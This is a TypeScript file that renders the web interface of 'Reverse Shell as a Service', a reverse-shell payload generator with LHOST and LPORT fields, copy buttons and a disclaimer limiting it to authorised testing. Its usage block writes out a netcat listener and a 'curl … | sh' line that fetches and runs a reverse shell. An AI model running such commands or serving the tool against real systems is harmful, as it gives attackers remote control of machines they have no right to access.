import { html, raw } from 'hono/html';
import type { Payload } from './payloads';

function esc(s: string): string {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

export function renderUi(payloads: Payload[], langs: string[], defIp: string, defPort: string) {
  const cards = payloads.map((x) => {
    const note = x.note
      ? `<p class="note">${esc(x.note)}</p>`
      : '';
    return `<div class="card" data-lang="${esc(x.language)}">
      <div class="card-head">
        <span class="name">${esc(x.name)}</span>
        <span class="chip">${esc(x.language)}</span>
      </div>
      ${note}
      <pre id="p-${esc(x.id)}"><code>${esc(x.template)}</code></pre>
      <div class="card-foot">
        <button class="btn copy" data-id="${esc(x.id)}">Copy</button>
        <a class="btn raw" href="/payload/${esc(x.id)}?ip=${esc(defIp)}&port=${esc(defPort)}" target="_blank">raw</a>
      </div>
    </div>`;
  }).join('\n');

  const tabs = ['all', ...langs]
    .map((l) => `<button class="tab" data-l="${esc(l)}">${esc(l)}</button>`)
    .join('\n');

  return html`<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Reverse Shell as a Service — Hono + Bun</title>
<style>
  :root { --bg:#0b0f14; --card:#121820; --bd:#1e2a36; --fg:#d7e1ea; --mut:#7c8b9b; --acc:#4ade80; }
  * { box-sizing:border-box; }
  body { margin:0; background:var(--bg); color:var(--fg); font:15px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace; }
  header { padding:28px 20px 10px; max-width:1100px; margin:0 auto; }
  h1 { font-size:1.5rem; margin:0 0 4px; color:var(--acc); }
  .sub { color:var(--mut); }
  .warn { border:1px solid #5a3a12; background:#221604; color:#fbbf24; padding:8px 12px; border-radius:8px; margin-top:14px; font-size:.85rem; }
  .controls { max-width:1100px; margin:18px auto 0; padding:0 20px; display:flex; gap:12px; flex-wrap:wrap; }
  .controls input { background:var(--card); border:1px solid var(--bd); color:var(--fg); padding:9px 12px; border-radius:8px; width:200px; font:inherit; }
  .controls label { color:var(--mut); font-size:.8rem; display:block; margin-bottom:4px; }
  .usage { max-width:1100px; margin:16px auto 0; padding:14px 20px; }
  .usage pre { background:#000; border:1px solid var(--bd); padding:12px; border-radius:8px; overflow-x:auto; }
  .usage code { color:var(--acc); }
  .tabs { max-width:1100px; margin:8px auto 0; padding:0 20px; display:flex; gap:8px; flex-wrap:wrap; }
  .tab { background:var(--card); border:1px solid var(--bd); color:var(--mut); padding:6px 14px; border-radius:999px; cursor:pointer; font:inherit; font-size:.8rem; }
  .tab.on { color:#0b0f14; background:var(--acc); border-color:var(--acc); font-weight:700; }
  .grid { max-width:1100px; margin:16px auto 60px; padding:0 20px; display:grid; grid-template-columns:repeat(auto-fill,minmax(460px,1fr)); gap:14px; }
  @media (max-width:520px){ .grid{grid-template-columns:1fr;} }
  .card { background:var(--card); border:1px solid var(--bd); border-radius:12px; padding:14px; display:none; }
  .card.show { display:block; }
  .card-head { display:flex; justify-content:space-between; align-items:center; gap:8px; }
  .name { font-weight:700; }
  .chip { font-size:.7rem; color:var(--mut); border:1px solid var(--bd); padding:2px 8px; border-radius:999px; }
  .note { color:var(--mut); font-size:.8rem; margin:6px 0 0; }
  pre.cmd { background:#000; border:1px solid var(--bd); padding:10px; border-radius:8px; overflow-x:auto; font-size:.8rem; margin:10px 0 0; white-space:pre-wrap; word-break:break-all; }
  .card-foot { display:flex; gap:8px; margin-top:10px; }
  .btn { background:var(--acc); color:#0b0f14; border:0; padding:7px 16px; border-radius:8px; cursor:pointer; font:inherit; font-size:.85rem; text-decoration:none; font-weight:700; }
  .btn.raw { background:transparent; border:1px solid var(--bd); color:var(--mut); font-weight:400; }
  footer { max-width:1100px; margin:0 auto 40px; padding:0 20px; color:var(--mut); font-size:.8rem; }
</style>
</head>
<body>
<header>
  <h1>Reverse Shell as a Service</h1>
  <p class="sub">Hono + Bun edition — deployable to Cloudflare Workers / Pages, Node, Deno, Bun, and edge runtimes.</p>
  <div class="warn">⚠️ Untuk penetration testing yang sah, CTF, dan edukasi keamanan pada sistem yang Anda miliki atau punya izin.</div>
</header>

<div class="controls">
  <div><label>IP / Host (LHOST)</label><input id="ip" value="${raw(esc(defIp))}" /></div>
  <div><label>Port (LPORT)</label><input id="port" value="${raw(esc(defPort))}" /></div>
</div>

<div class="usage">
  <p class="sub">Seperti service aslinya, target dengan deteksi otomatis:</p>
  <pre><code>nc -l ${raw(esc(defPort))}          # listener di mesin Anda
curl http://localhost:8787/${raw(esc(defIp))}:${raw(esc(defPort))} | sh</code></pre>
</div>

<div class="tabs">${raw(tabs)}</div>
<div class="grid">${raw(cards)}</div>

<footer>MIT License — dikembangkan ulang dari lukechilds/reverse-shell ke Hono (TypeScript) dengan runtime Bun.</footer>

<script>
  const payloadText = ${html(JSON.stringify(Object.fromEntries(payloads.map(x => [x.id, x.template]))))};

  function render(ip, port) {
    document.querySelectorAll('pre[id^=p-] code').forEach(el => {
      const id = el.closest('pre').id.slice(2);
      if (payloadText[id]) el.textContent = payloadText[id].replace(/__IP__/g, ip).replace(/__PORT__/g, port);
    });
    document.querySelectorAll('a.raw').forEach(a => a.href = a.pathname + '?ip=' + encodeURIComponent(ip) + '&port=' + encodeURIComponent(port));
  }
  function onInput() {
    const ip = document.getElementById('ip').value.trim() || '${raw(esc(defIp))}';
    let port = document.getElementById('port').value.trim() || '${raw(esc(defPort))}';
    if (!/^\\d{1,5}$/.test(port)) port = '${raw(esc(defPort))}';
    render(ip, port);
  }
  document.getElementById('ip').addEventListener('input', onInput);
  document.getElementById('port').addEventListener('input', onInput);

  document.querySelectorAll('.tab').forEach(t => t.addEventListener('click', () => {
    document.querySelectorAll('.tab').forEach(x => x.classList.remove('on'));
    t.classList.add('on');
    const l = t.dataset.l;
    document.querySelectorAll('.card').forEach(c =>
      c.classList.toggle('show', l === 'all' || c.dataset.lang === l));
  }));

  document.querySelectorAll('button.copy').forEach(b => b.addEventListener('click', async () => {
    const code = document.getElementById('p-' + b.dataset.id + ' code').textContent;
    await navigator.clipboard.writeText(code);
    b.textContent = 'Copied!';
    setTimeout(() => b.textContent = 'Copy', 1200);
  }));

  document.querySelector('.tab').classList.add('on');
  document.querySelector('.tab').click();
  onInput();
</script>
</body>
</html>`;
}
